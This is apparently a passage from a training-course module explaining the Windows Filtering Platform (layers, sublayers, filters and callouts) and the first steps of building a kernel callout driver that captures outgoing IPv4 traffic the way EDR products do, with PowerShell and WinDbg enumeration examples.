</div>

While it's possible to capture network traffic in user mode through libraries like [Npcap](https://npcap.com/) or [WinPcap](https://www.winpcap.org/), security products such as EDRs typically implement their traffic capture and filtering logic through specialized kernel-mode drivers, namely `Network Filtering Drivers`. These drivers not only enable traffic monitoring but also provide the ability to `allow`, `filter`, or `block` traffic across various layers of the TCP/IP stack.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring and filtering network traffic align with MITRE D3FEND techniques such as 
            <a href="https://d3fend.mitre.org/technique/d3f:NetworkTrafficFiltering/">Network Traffic Filtering (D3-NTF)</a>, 
            <a href="https://d3fend.mitre.org/technique/d3f:InboundTrafficFiltering/">Inbound Traffic Filtering (D3-ITF)</a>, and 
            <a href="https://d3fend.mitre.org/technique/d3f:OutboundTrafficFiltering/">Outbound Traffic Filtering (D3-OTF)</a>.
        </p>
    </div>
</div>

The primary framework used for this purpose is the [Windows Filtering Platform (WFP)](https://learn.microsoft.com/en-us/windows/win32/fwp/windows-filtering-platform-start-page), which provides several interfaces for capturing and filtering network traffic at the kernel level. While we won’t explore all the complexities of the framework, which is quite extensive, we will concentrate on the essential concepts and main components needed to create a `callout` (a specialized `callback` in WFP) that activates for every packet at a specific layer of the TCP/IP stack. Our objective is to register a `callout` that will execute whenever a particular traffic event is triggered. Given the vast scope of WFP and its nature as an entire topic on its own, which can be challenging to fully understand at first glance, we will approach it gradually, concentrating only on the most essential elements.

A WFP driver that implements one or more callouts is also referred to as a [Callout Driver](https://learn.microsoft.com/en-us/windows-hardware/drivers/network/introduction-to-windows-filtering-platform-callout-drivers).

---
## Windows Filtering Platform (WFP)

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

A network filtering driver using the Windows Filtering Platform (WFP) interface consists of four main components: `Layers`, `Sublayers`, `Filters`, and `Callouts`.

#### Layers

`Layers` represent specific `interception points` within the network stack where filters can be applied. Each layer corresponds to a distinct stage in packet processing, such as the establishment of a TCP connection, the reception of a UDP packet, an outbound IPv4 connection, or an inbound IPv6 connection. Available WFP layers are [fully documented by Microsoft](https://learn.microsoft.com/en-us/windows/win32/fwp/management-filtering-layer-identifiers-).

Below is a table outlining some of the available layers and the network traffic operations they correspond to:

| Layer Identifier                          | Description                                                                                             |   |
| ----------------------------------------- | ------------------------------------------------------------------------------------------------------- | - |
| `FWPM_LAYER_INBOUND_IPPACKET_V4`          | Filters incoming IPv4 packets after IP header parsing, before IPsec decryption or reassembly.           |   |
| `FWPM_LAYER_OUTBOUND_IPPACKET_V4`         | Filters outgoing IPv4 packets before fragmentation; IP header processing is complete.                   |   |
| `FWPM_LAYER_IPFORWARD_V4`                 | Filters IPv4 packets in the forwarding path, when a received packet is forwarded.                       |   |
| `FWPM_LAYER_INBOUND_TRANSPORT_V4`         | Filters incoming IPv4 packets after transport header parsing, before transport layer processing.        |   |
| `FWPM_LAYER_OUTBOUND_TRANSPORT_V4`        | Filters outgoing IPv4 packets after passing to the network layer, before network layer processing.      |   |
| `FWPM_LAYER_STREAM_V4`                    | Filters bidirectional TCP stream data for IPv4.                                                         |   |
| `FWPM_LAYER_DATAGRAM_DATA_V4`             | Filters bidirectional datagram data (e.g., UDP) for IPv4.                                               |   |
| `FWPM_LAYER_INBOUND_ICMP_ERROR_V4`        | Filters incoming ICMP error messages for IPv4.                                                          |   |
| `FWPM_LAYER_OUTBOUND_ICMP_ERROR_V4`       | Filters outgoing ICMP error messages for IPv4.                                                          |   |
| `FWPM_LAYER_ALE_AUTH_CONNECT_V4`          | Authorizes outgoing IPv4 TCP connections and non-TCP traffic based on the first packet sent.            |   |
| `FWPM_LAYER_ALE_AUTH_RECV_ACCEPT_V4`      | Authorizes incoming IPv4 TCP connections and non-TCP traffic based on the first packet received.        |   |
| `FWPM_LAYER_ALE_FLOW_ESTABLISHED_V4`      | Notifies when an IPv4 TCP connection is established or non-TCP traffic is authorized.                   |   |
| `FWPM_LAYER_ALE_AUTH_LISTEN_V4`           | Authorizes IPv4 TCP listen requests.                                                                    |   |
| `FWPM_LAYER_ALE_RESOURCE_ASSIGNMENT_V4`   | Authorizes transport port assignments, bind requests, promiscuous mode, and raw mode requests for IPv4. |   |
| `FWPM_LAYER_ALE_RESOURCE_RELEASE_V4`      | Handles the release of resources previously allocated in IPv4.                                          |   |
| `FWPM_LAYER_ALE_ENDPOINT_CLOSURE_V4`      | Tracks deactivation of connected IPv4 TCP flows or UDP sockets.                                         |   |
| `FWPM_LAYER_ALE_CONNECT_REDIRECT_V4`      | Modifies remote address and/or port of outgoing IPv4 TCP connections.                                   |   |
| `FWPM_LAYER_ALE_BIND_REDIRECT_V4`         | Modifies local address and/or port during bind operations on IPv4 TCP or UDP sockets.                   |   |
| `FWPM_LAYER_STREAM_PACKET_V4`             | Inspects IPv4 TCP packets, including handshake and flow control exchanges.                              |   |
| `FWPM_LAYER_INBOUND_MAC_FRAME_ETHERNET`   | Filters inbound Ethernet MAC frames after MAC layer processing, before framing layer processing.        |   |
| `FWPM_LAYER_OUTBOUND_MAC_FRAME_ETHERNET`  | Filters outbound Ethernet MAC frames after framing layer processing, before MAC layer processing.       |   |
| `FWPM_LAYER_INBOUND_MAC_FRAME_NATIVE`     | Filters inbound native MAC frames after MAC layer processing, before framing layer processing.          |   |
| `FWPM_LAYER_OUTBOUND_MAC_FRAME_NATIVE`    | Filters outbound native MAC frames after framing layer processing, before MAC layer processing.         |   |

We can also use the `Get-FwLayer` command from the [wtf-wfp](https://github.com/zeronetworks/WTF-WFP) module (which relies on the `NtObjectManager` module) to view the available layers within the system:

```powershell
PS C:\> Get-FwLayer

KeyName                                       Name
-------                                       ----
FWPM_LAYER_OUTBOUND_IPPACKET_V6               Outbound IP Packet v6 Layer
FWPM_LAYER_ALE_RESOURCE_ASSIGNMENT_V6         ALE Resource Assignment v6 Layer
FWPM_LAYER_IPFORWARD_V4_DISCARD               IP Forward v4 Discard Layer
FWPM_LAYER_ALE_AUTH_LISTEN_V4                 ALE Listen v4 Layer
FWPM_LAYER_STREAM_V6_DISCARD                  Stream v6 Discard Layer
FWPM_LAYER_OUTBOUND_ICMP_ERROR_V6_DISCARD     Outbound ICMP Error v6 Discard Layer
FWPM_LAYER_RPC_PROXY_CONN                     RPC Proxy Connect Layer
FWPM_LAYER_OUTBOUND_MAC_FRAME_NATIVE          Outbound Native MAC Layer
FWPM_LAYER_OUTBOUND_TRANSPORT_V6              Outbound Transport v6 Layer
FWPM_LAYER_ALE_RESOURCE_ASSIGNMENT_V4_DISCARD ALE Resource Assignment v4 Discard Layer
FWPM_LAYER_IPSEC_KM_DEMUX_V4                  IPsec KM Demux v4 Layer
FWPM_LAYER_RPC_EP_ADD                         RPC EP ADD Layer
FWPM_LAYER_KM_AUTHORIZATION                   Keying Module Authorization Layer
FWPM_LAYER_INBOUND_MAC_FRAME_ETHERNET         Inbound Ethernet Layer
FWPM_LAYER_OUTBOUND_MAC_FRAME_NATIVE_FAST     Outbound Native MAC Layer fast
FWPM_LAYER_STREAM_V4_DISCARD                  Stream v4 Discard Layer
FWPM_LAYER_INBOUND_IPPACKET_V4                Inbound IP Packet v4 Layer
FWPM_LAYER_ALE_AUTH_RECV_ACCEPT_V6_DISCARD    ALE Receive/Accept v6 Discard Layer
FWPM_LAYER_INBOUND_ICMP_ERROR_V6              Inbound ICMP Error v6 Layer
FWPM_LAYER_ALE_FLOW_ESTABLISHED_V6            ALE Flow Established v6 Layer
FWPM_LAYER_ALE_RESOURCE_RELEASE_V4            ALE Resource Release v4 Layerd

<SNIP>
```

#### Sublayers 

Sublayers are used to organize filters into `logical groups`. Each sublayer can contain multiple filters and is assigned a `weight` (priority) that determines the `order` in which filters are evaluated within the Windows Filtering Platform. For instance, a firewall might define its own sublayer for enforcing rules, separate from the one used by an antivirus. This separation allows for `better conflict management` between filters by assigning appropriate priorities. Each sublayer is identified by a unique `GUID`.

A sublayer is described by the [`FWPM_SUBLAYER0`](https://learn.microsoft.com/en-us/windows/win32/api/fwpmtypes/ns-fwpmtypes-fwpm_sublayer0) structure:

```cpp
typedef struct FWPM_SUBLAYER0_ {
  GUID               subLayerKey;
  FWPM_DISPLAY_DATA0 displayData;
  UINT32             flags;
  GUID               *providerKey;
  FWP_BYTE_BLOB      providerData;
  UINT16             weight;
} FWPM_SUBLAYER0;
```

Active sublayers can be enumerated using the `Get-FwSubLayer` command. At this stage, we haven't added any sublayers yet, so we can only see the built-in sublayers provided by Windows:

```powershell
PS C:\> Get-FwSubLayer

KeyName                                     Name
-------                                     ----
FWPM_SUBLAYER_RPC_AUDIT                     RPC Built-in Audit Sublayer
FWPM_SUBLAYER_SECURE_SOCKET                 WFP Built-in Secure Socket Sublayer
{9ba30013-c84e-47e5-ac6e-1e1aed72fa69}      Microsoft Corporation
{09a47e38-fa97-471b-b123-18bcd7e65071}      WFP Built-in MPSSVC Enterprise Data Protection Sublayer
FWPM_SUBLAYER_TCP_TEMPLATES                 WFP Built-in TCP Templates Sublayer
FWPM_SUBLAYER_UNIVERSAL                     WFP Built-in Universal Sublayer
FWPM_SUBLAYER_IPSEC_DOSP                    WFP Built-in IPsec DoS Protection Sublayer
FWPM_SUBLAYER_IPSEC_FORWARD_OUTBOUND_TUNNEL WFP Built-in IPsec Forward Outbound Tunnel Sublayer
FWPM_SUBLAYER_TCP_CHIMNEY_OFFLOAD           WFP Built-in TCP Chimney Offload Sublayer
FWPM_SUBLAYER_IPSEC_SECURITY_REALM          WFP Built-in IPsec Security Realm Sublayer
FWPM_SUBLAYER_TEREDO                        WFP Built-in Edge Traversal Sublayer
FWPM_SUBLAYER_IPSEC_TUNNEL                  WFP Built-in IPsec Tunnel Sublayer
FWPM_SUBLAYER_INSPECTION                    WFP Built-in Inspection Sublayer
{1ec6c7e1-fdd9-478a-b55f-ff8ba1d2c17d}      WFP Built-in MPSSVC Tenant Restrictions Sublayer
FWPM_SUBLAYER_LIPS                          WFP Built-in Legacy IPsec Sublayer
MICROSOFT_DEFENDER_SUBLAYER_FIREWALL        WFP Built-in MPSSVC Windows Firewall Sublayer
MICROSOFT_DEFENDER_SUBLAYER_WSH             WFP Built-in MPSSVC Windows Service Hardening Sublayer
MICROSOFT_DEFENDER_SUBLAYER_QUARANTINE      WFP Built-in MPSSVC Quarantine Sublayer
```

We can also view the `weight` of each sublayer using the following PowerShell command. A higher sublayer weight indicates greater `priority`, meaning that the filters associated with it will be evaluated before those in sublayers with lower weights. 

```powershell
PS C:\> Get-FwSubLayer | Sort-Object Weight -Desc | Select-Object KeyName,Weight

KeyName                                     Weight
-------                                     ------
FWPM_SUBLAYER_RPC_AUDIT                      49152
{9ba30013-c84e-47e5-ac6e-1e1aed72fa69}       40961
FWPM_SUBLAYER_IPSEC_TUNNEL                   40960
FWPM_SUBLAYER_IPSEC_FORWARD_OUTBOUND_TUNNEL  36864
FWPM_SUBLAYER_IPSEC_DOSP                     34816
FWPM_SUBLAYER_UNIVERSAL                      32768
FWPM_SUBLAYER_LIPS                           32767
FWPM_SUBLAYER_SECURE_SOCKET                  16384
FWPM_SUBLAYER_IPSEC_SECURITY_REALM           12288
FWPM_SUBLAYER_TCP_TEMPLATES                   8704
FWPM_SUBLAYER_TCP_CHIMNEY_OFFLOAD             8192
{3c1cd879-1b8c-4ab4-8f83-5ed129176ef3}        4096
{1ec6c7e1-fdd9-478a-b55f-ff8ba1d2c17d}           6
{09a47e38-fa97-471b-b123-18bcd7e65071}           5
MICROSOFT_DEFENDER_SUBLAYER_QUARANTINE           4
MICROSOFT_DEFENDER_SUBLAYER_WSH                  3
MICROSOFT_DEFENDER_SUBLAYER_FIREWALL             2
FWPM_SUBLAYER_TEREDO                             1
FWPM_SUBLAYER_INSPECTION                         0
```

Some of the built-in sublayers are [documented by Microsoft](https://learn.microsoft.com/en-us/windows/win32/fwp/management-filtering-sublayer-identifiers).

#### Filters & Callouts

Filters are `rules` that define what action should be taken on a network packet when it matches certain criteria. Each filter is associated with a specific layer and, optionally, with a sublayer. Current filters can be listed using the `Get-FwFilter` command. Each filter includes an `ActionType`, which we will examine later, that determines how the filter should respond to the specific operation associated with the layer it is applied to:

```powershell
PS C:\> Get-FwFilter

FilterId ActionType         Name
-------- ----------         ----
67009    CalloutUnknown     Query User
30       Block              Boot Time Filter
69194    Permit             Core Networking Diagnostics - ICMP Echo Request (ICMPv4-In)
67266    Permit             Game Bar
67455    Permit             Allow incoming TCP to PeerDistSvc
69345    Permit             Allow outgoing WSD from PeerDistSvc
67572    Permit             Boot Time Filter
67149    Permit             Wireless Display Infrastructure Back Channel (TCP-In)
67557    Permit             Boot Time Filter
66243    Permit             AppContainerBoottimeFilter
67377    Permit             Allow Grouping to send to port 3587

<SNIP>
```

We can count the number of filters per sublayer using the following method. There are five built-in sublayers, and each one contains a certain number of filters:

```powershell
PS C:\> Get-FwFilter | Group-Object -Property SubLayerKeyName | Select-Object Name,Count

Name                                   Count
----                                   -----
MICROSOFT_DEFENDER_SUBLAYER_FIREWALL     959
MICROSOFT_DEFENDER_SUBLAYER_WSH          295
MICROSOFT_DEFENDER_SUBLAYER_QUARANTINE    26
FWPM_SUBLAYER_TEREDO                     266
{3c1cd879-1b8c-4ab4-8f83-5ed129176ef3}     6
FWPM_SUBLAYER_INSPECTION                   6
```

We can also view the number of filters per layer using the following method. Some of the most frequently used layers are `FWPM_LAYER_ALE_AUTH_RECV_ACCEPT_V4` and `FWPM_LAYER_ALE_AUTH_RECV_ACCEPT_V6`, which operate at the [Application Layer Enforcement (ALE)](https://learn.microsoft.com/en-us/windows/win32/fwp/application-layer-enforcement--ale-) level. These filters trigger when an incoming TCP connection over IPv4/IPv6 is accepted, such as through the [accept()](https://learn.microsoft.com/en-us/windows/win32/api/winsock2/nf-winsock2-accept) function in `WinSock2.h`. For UDP, the filters are activated when the first incoming UDP packet is received:

```powershell
PS C:\> Get-FwFilter | Group-Object -Property LayerKeyName | Select-Object Name,Count

Name                                      Count
----                                      -----
FWPM_LAYER_ALE_AUTH_LISTEN_V6                69
FWPM_LAYER_ALE_AUTH_RECV_ACCEPT_V4          408
FWPM_LAYER_ALE_AUTH_CONNECT_V4               85
FWPM_LAYER_ALE_AUTH_RECV_ACCEPT_V6          532
FWPM_LAYER_ALE_RESOURCE_ASSIGNMENT_V4        67
FWPM_LAYER_ALE_RESOURCE_ASSIGNMENT_V6        64
FWPM_LAYER_ALE_AUTH_LISTEN_V4                71
FWPM_LAYER_INBOUND_TRANSPORT_V4_DISCARD       4
FWPM_LAYER_INBOUND_ICMP_ERROR_V4              7
FWPM_LAYER_ALE_AUTH_CONNECT_V6              101
FWPM_LAYER_OUTBOUND_ICMP_ERROR_V4            16
FWPM_LAYER_INBOUND_MAC_FRAME_NATIVE_FAST      1
FWPM_LAYER_ALE_FLOW_ESTABLISHED_V6            3
FWPM_LAYER_INBOUND_TRANSPORT_V6_DISCARD       4
FWPM_LAYER_OUTBOUND_ICMP_ERROR_V6            12
FWPM_LAYER_INBOUND_ICMP_ERROR_V6              7
FWPM_LAYER_ALE_FLOW_ESTABLISHED_V4            3
FWPM_LAYER_OUTBOUND_TRANSPORT_FAST            1
FWPM_LAYER_STREAM_V6                          1
FWPM_LAYER_OUTBOUND_MAC_FRAME_NATIVE_FAST     1
FWPM_LAYER_IPFORWARD_V4                       1
FWPM_LAYER_IPFORWARD_V6                       1
FWPM_LAYER_INBOUND_TRANSPORT_FAST             1
FWPM_LAYER_STREAM_V4                          1
```

A WFP filter is described by the [FWPM_FILTER0](https://learn.microsoft.com/en-us/windows/win32/api/fwpmtypes/ns-fwpmtypes-fwpm_filter0) structure:

```cpp
typedef struct FWPM_FILTER0_ {
  GUID                   filterKey;
  FWPM_DISPLAY_DATA0     displayData;
  UINT32                 flags;
  GUID                   *providerKey;
  FWP_BYTE_BLOB          providerData;
  GUID                   layerKey;
  GUID                   subLayerKey;
  FWP_VALUE0             weight;
  UINT32                 numFilterConditions;
  FWPM_FILTER_CONDITION0 *filterCondition;
  FWPM_ACTION0           action;
  union {
    UINT64 rawContext;
    GUID   providerContextKey;
  };
  GUID                   *reserved;
  UINT64                 filterId;
  FWP_VALUE0             effectiveWeight;
} FWPM_FILTER0;
```

This structure contains relevant members such as `filterKey`, which holds a `GUID` identifying the filter; `display_data` (of type [`FWPM_DISPLAY_DATA0`](https://learn.microsoft.com/en-us/windows/win32/api/fwptypes/ns-fwptypes-fwpm_display_data0)), which contains human-readable annotations describing the filter; and `layerKey`, which defines the layer on which the filter operates (e.g., `FWPM_LAYER_OUTBOUND_TRANSPORT_V4` for filtering outgoing IPv4 packets). The `layerKey` member holds the GUID of the layer to which the filter is associated. As mentioned before, multiple filters can be associated with the same sublayer. The structure also contains the `weight` member, which indicates the filter's priority compared to others. The higher the weight, the higher priority the filter has in the callout execution order.

A filter may also be activated only if it meets a specific set of conditions, which are detailed in the [`FWPM_FILTER_CONDITION0`](https://learn.microsoft.com/en-us/windows/win32/api/fwpmtypes/ns-fwpmtypes-fwpm_filter_condition0) structure:

```cpp
typedef struct FWPM_FILTER_CONDITION0_ {
  GUID                 fieldKey;
  FWP_MATCH_TYPE       matchType;
  FWP_CONDITION_VALUE0 conditionValue;
} FWPM_FILTER_CONDITION0;
```

Next, we will find an important field called action, of type [`FWPM_ACTION0`](https://learn.microsoft.com/en-us/windows/win32/api/fwpmtypes/ns-fwpmtypes-fwpm_action0):

```cpp
typedef struct FWPM_ACTION0_ {
  FWP_ACTION_TYPE type;
  union {
    GUID filterType;
    GUID calloutKey;
  };
} FWPM_ACTION0;
```

This member dictates how the filter should behave when the operation described by the layer it monitors occurs. The behavior is determined through the `Type` member, which can take the following values:

| Action                             | Description                                             | Code         |
|------------------------------------|---------------------------------------------------------|--------------|
| `FWP_ACTION_BLOCK`                 | Block the traffic.                                      | `0x00000001` |
| `FWP_ACTION_PERMIT`               | Permit the traffic.                                     | `0x00000002` |
| `FWP_ACTION_CALLOUT_TERMINATING`  | Invoke a callout that always returns block or permit.   | `0x00000003` |
| `FWP_ACTION_CALLOUT_INSPECTION`   | Invoke a callout that never returns block or permit.    | `0x00000004` |
| `FWP_ACTION_CALLOUT_UNKNOWN`      | Invoke a callout that may return block or permit.       | `0x00000005` |


For instance, if the `layerKey` is set to `FWPM_LAYER_INBOUND_TRANSPORT_V4` and the action type is `FWP_ACTION_BLOCK`, all incoming TCP traffic over IPv4 will be blocked on the system. If the action type is `FWP_ACTION_PERMIT`, the traffic will be allowed. What we're interested in here is the `FWP_ACTION_FLAG_TERMINATING` action. Although it might seem counterintuitive, this action indicates that all traffic events for the layer should be `redirected` to a callout for `inspection`. The callout will then decide, based on its analysis, whether the TCP packet should be `allowed` through or `not`.

These same actions can be enumerated as follows with PowerShell. In the following command output, we can see `76` filters that dispatch decisions to a callout for further inspection:

```powershell
PS C:\> Get-FwFilter | Group-Object -Property ActionType | Select-Object Name,Count

Name               Count
----               -----
CalloutTerminating    76
Permit              1276
Block                 79
CalloutInspection     12
CalloutUnknown        18
```

Two structures are required to register a callout: [`FWPS_CALLOUT0`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fwpsk/ns-fwpsk-fwps_callout0_) and [`FWPM_CALLOUT0`](https://learn.microsoft.com/en-us/windows/win32/api/fwpmtypes/ns-fwpmtypes-fwpm_callout0). The `FWPS_CALLOUT0` structure defines the data that is required for a callout driver to register a callout with the filter engine:

```cpp
typedef struct FWPS_CALLOUT0_ {
  GUID                                calloutKey;
  UINT32                              flags;
  FWPS_CALLOUT_CLASSIFY_FN0           classifyFn;
  FWPS_CALLOUT_NOTIFY_FN0             notifyFn;
  FWPS_CALLOUT_FLOW_DELETE_NOTIFY_FN0 flowDeleteFn;
} FWPS_CALLOUT0;
```

`classifyFn`, `notifyFn`, and `flowDeleteFn` are pointers to functions. `notifyFn` points to a function that is called when an event associated with the callout occurs, while `flowDeleteFn` is invoked when a data flow being processed by the callout is terminated, we will later implement a simple body for these functions since they are mandatory, but they will be irrelevant to us.

What matters most here is `classifyFn`, which is the pointer to the callout function that will be invoked each time the specified event occurs. For instance, if the filter type is set to `FWPM_LAYER_INBOUND_TRANSPORT_V4`, our callout will be triggered for every incoming TCP segment over IPv4, and it will be the callout's responsibility to decide whether the packet should be `allowed` through or `not`.

The `FWPM_CALLOUT0` structure stores the state that is associated with a callout. It will include information such as the callout's GUID, which must also be specified in `calloutKey`, as well as `displayData`, and `applicableLayer`, which should be `compatible` with the layer defined in the filter.

```cpp
typedef struct FWPM_CALLOUT0_ {
  GUID               calloutKey;
  FWPM_DISPLAY_DATA0 displayData;
  UINT32             flags;
  GUID               *providerKey;
  FWP_BYTE_BLOB      providerData;
  GUID               applicableLayer;
  UINT32             calloutId;
} FWPM_CALLOUT0;
```

For each operation described by the various layers, the kernel must notify the drivers to invoke the corresponding callouts associated with that operation. On WinDbg, we can enumerate all the callouts registered by the `callout drivers` using the following JavaScript script. Note that the script is designed for Windows 10 22H2.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The following script is located at  <code>C:\Kernel-Telemetry-Dev\Artifacts\wfp-enum.js</code>.
</p>
    </div>
</div>


```js
"use strict";

function initializeScript() {
    return [new host.apiVersionSupport(1, 9)];
}

function invokeScript() {
    const ctl = host.namespace.Debugger.Utility.Control;
    const log = host.diagnostics.debugLog;

    const maxIterations = 200; 

    for (let i = 0; i < maxIterations; i++) {
        const cmd = `.printf "%y\n", poi(poi(poi(netio!gWfpGlobal)+198)+(50*${i})+10)`;
        try {

            const output = ctl.ExecuteCommand(cmd);

            if(output[0] != "00000000`00000000 ") {
                log(`[${i}] ` + output[0] + "\n");
            }  

        } catch (e) {
            log(`Error: ${i}: ${e.message}\n`);
            break;
        }
    }
}
```

After execution, the script will attempt to identify the first 200 callout addresses registered by all callout drivers. This will include entries like `tcpip.sys`, which is responsible for implementing the TCP/IP stack on Windows, and [mpsdrv.sys](https://batcmd.com/windows/10/services/mpsdrv/), the Windows Defender Firewall Authorization Driver. It is normal to see callouts from `mpsdrv.sys` since a firewall naturally uses callouts to `monitor` and `inspect` network traffic.

```shell
0: kd> .scriptrun C:\Kernel-Telemetry-Dev\Artifacts\wfp-enum.js

JavaScript script successfully loaded from 'C:\Kernel-Telemetry-Dev\Artifacts\wfp-enum.js'
[1] tcpip!IPSecInboundTransportFilterCalloutClassifyV4 (fffff803`44331d50) 
[2] tcpip!IPSecInboundTransportFilterCalloutClassifyV6 (fffff803`44331ea0) 
[3] tcpip!IPSecOutboundTransportFilterCalloutClassifyV4 (fffff803`44332d90) 
[4] tcpip!IPSecOutboundTransportFilterCalloutClassifyV6 (fffff803`44332ec0) 
[5] tcpip!IPSecInboundTunnelFilterCalloutClassifyV4 (fffff803`443323f0) 
[6] tcpip!IPSecInboundTunnelFilterCalloutClassifyV6 (fffff803`443324c0) 
[7] tcpip!IPSecOutboundTunnelFilterCalloutClassifyV4 (fffff803`443333a0) 
[8] tcpip!IPSecOutboundTunnelFilterCalloutClassifyV6 (fffff803`44333470) 
[9] tcpip!IPSecForwardInboundTunnelFilterCalloutClassifyV4 (fffff803`44331200) 
[10] tcpip!IPSecAleConnectCalloutClassify (fffff803`44330c50) 
[11] tcpip!WfpEnforceSilentDrop (fffff803`44174900) 

<SNIP>

[109] mpsdrv!MpsQueryUserCallout (fffff803`54401040) 
[110] mpsdrv!MpsLoggingCallout (fffff803`54407790) 
[118] mpsdrv!MpsSecondaryConnectionsCallout (fffff803`54401460) 

<SNIP>

```

We can also list the names of the callouts along with their GUIDs using the `Get-FwCallout` command. 

```powershell
PS C:\> Get-FwCallout

KeyName                                                Name
-------                                                ----
FWPM_CALLOUT_IPSEC_INBOUND_TRANSPORT_V6                WFP Built-in IPsec Inbound Transport v6 Layer Callout
{b2d11c73-b4ef-47d1-b665-58e6ba9fe200}                 windefend_datagram_v4
FWPM_CALLOUT_IPSEC_OUTBOUND_TRANSPORT_V6               WFP Built-in IPsec Outbound Transport v6 Layer Callout
{8e449839-f477-11df-85ce-78e7d1810190}                 NDU Outbound Mac Frame Native Callout
{8e44982d-f477-11df-85ce-78e7d1810190}                 NDU Flow Established V6 Callout
FWPM_CALLOUT_SET_OPTIONS_AUTH_CONNECT_LAYER_V4         WFP Built-in Set Option ALE Connect v4 Layer Callout
FWPM_CALLOUT_IPSEC_INBOUND_TUNNEL_ALE_ACCEPT_V6        WFP Built-in IPsec Inbound Tunnel ALE Receive/Accept v6 Layer...
FWPM_CALLOUT_IPSEC_INBOUND_TUNNEL_V6                   WFP Built-in IPsec Inbound Tunnel v6 Layer Callout
{8e44982f-f477-11df-85ce-78e7d1810190}                 NDU Inbound Transport Callout
FWPM_CALLOUT_IPSEC_FORWARD_INBOUND_TUNNEL_V6           WFP Built-in IPsec Forward Inbound Tunnel v6 Layer Callout
FWPM_CALLOUT_TCP_TEMPLATES_ACCEPT_LAYER_V4             WFP Built-in TCP Templates ALE Receive/Accept v4 Layer Callout
FWPM_CALLOUT_IPSEC_OUTBOUND_TRANSPORT_V4               WFP Built-in IPsec Outbound Transport v4 Layer Callout
FWPM_CALLOUT_EDGE_TRAVERSAL_ALE_RESOURCE_ASSIGNMENT_V6 WFP Built-in Edge Traversal ALE Resource Assignment v6 Layer ...
FWPM_CALLOUT_WFP_TRANSPORT_LAYER_V6_SILENT_DROP        WFP Built-in Silent Drop Transport v6 Discard Layer Callout
FWPM_CALLOUT_EDGE_TRAVERSAL_ALE_LISTEN_V6              WFP Built-in Edge Traversal ALE Listen v6 Layer Callout
{8e44982b-f477-11df-85ce-78e7d1810190}                 NDU Flow Established V4 Callout
{c3dbed20-0bb6-4bf3-828d-96732e1e011f}                 Windows Firewall: callout
{c3dbed20-0bb6-4bf3-828d-96732e1e011d}                 Windows Firewall: callout
{c3dbed20-0bb6-4bf3-828d-96732e1e0416}                 Windows Firewall: callout
{c3dbed20-0bb6-4bf3-828d-96732e1e0414}                 Windows Firewall: callout

<SNIP>

```

Some callouts do not have a GUID but an identifier, such as `FWPM_CALLOUT_IPSEC_INBOUND_TRANSPORT_V6` and `FWPM_CALLOUT_IPSEC_OUTBOUND_TRANSPORT_V4`, which are built-in callouts [documented by Microsoft](https://learn.microsoft.com/en-us/windows/win32/fwp/built-in-callout-identifiers).

---

Now that we have an initial overview of the WFP components, let's explore how we can leverage all the presented concepts and their associated structures to build a minimal network filtering driver based on WFP to filter traffic at the various layers we previously discussed.


# Network Traffic Interception & Filtering

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **svchost.exe**: `C:\Kernel-Telemetry-Test\Artifacts\svchost.exe`

---

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>NetworkFilter</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\NetworkFilter.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">If you're setting up a new filtering driver project from scratch, the template to use in Visual Studio is "<code>Kernel Mode Driver, Empty (KMDF)</code>". To use WFP, you must be careful to add the following libraries: "<code>$(DDK_LIB_PATH)\fwpkclnt.lib;$(DDK_LIB_PATH)\ndis.lib;$(SDK_LIB_PATH)\uuid.lib</code>" under Project -> Properties -> Linker -> Input -> Additional Dependencies, otherwise, you'll encounter lots of "<code>unresolved external symbol</code>" errors.
<br>The WDF projects provided in the solution located at <code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\</code> are already pre-configured this way.</p>
    </div>
</div>

Here, our driver's goal will be to set up a `callout` to be triggered for each operation occurring on the layers we monitor. To achieve this, we will gradually implement the various components we have, starting with the callout function. For now, we simply want to capture all `outgoing IPv4 traffic`, identify the source and destination `IP addresses`, source and destination `ports`, and determine the `process` that is responsible for the request.

#### Setting Up the GUIDs & Callout

First, we need to define the `GUIDs` for the both the `callout` and the `sublayer` using the `DEFINE_GUID` macro. 

```cpp
DEFINE_GUID(HTB_CALLOUT_GUID, 0x0bfddddd, 0xdddd, 0xddff, 0xdd, 0xdd, 0xda, 0xdd, 0xc9, 0xcb, 0xb8, 0xf4);
DEFINE_GUID(HTB_SUBLAYER_GUID,
	0xe1d364e8, 0xcd84, 0x4a4a, 0xfa, 0xdd, 0xdd, 0xdd, 0xaa, 0x3c, 0xff, 0x3e);
```

To define your GUIDs, make sure to follow the following format:

```shell
DEFINE_GUID(GUID_NAME, 0xXXXXXXXX, 0xYYYY, 0xZZZZ, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0xGG, 0xHH);
```

Where:

- `0xXXXXXXXX`: 32-bit integer (4 bytes)  
- `0xYYYY`: 16-bit integer (2 bytes)  
- `0xZZZZ`: 16-bit integer (2 bytes)  
- `0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0xGG, 0xHH`: 8 individual bytes (1 byte each)


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note that there cannot be two sublayers or two callouts with the same GUID, otherwise the driver will fail to load.</p>
    </div>
</div>


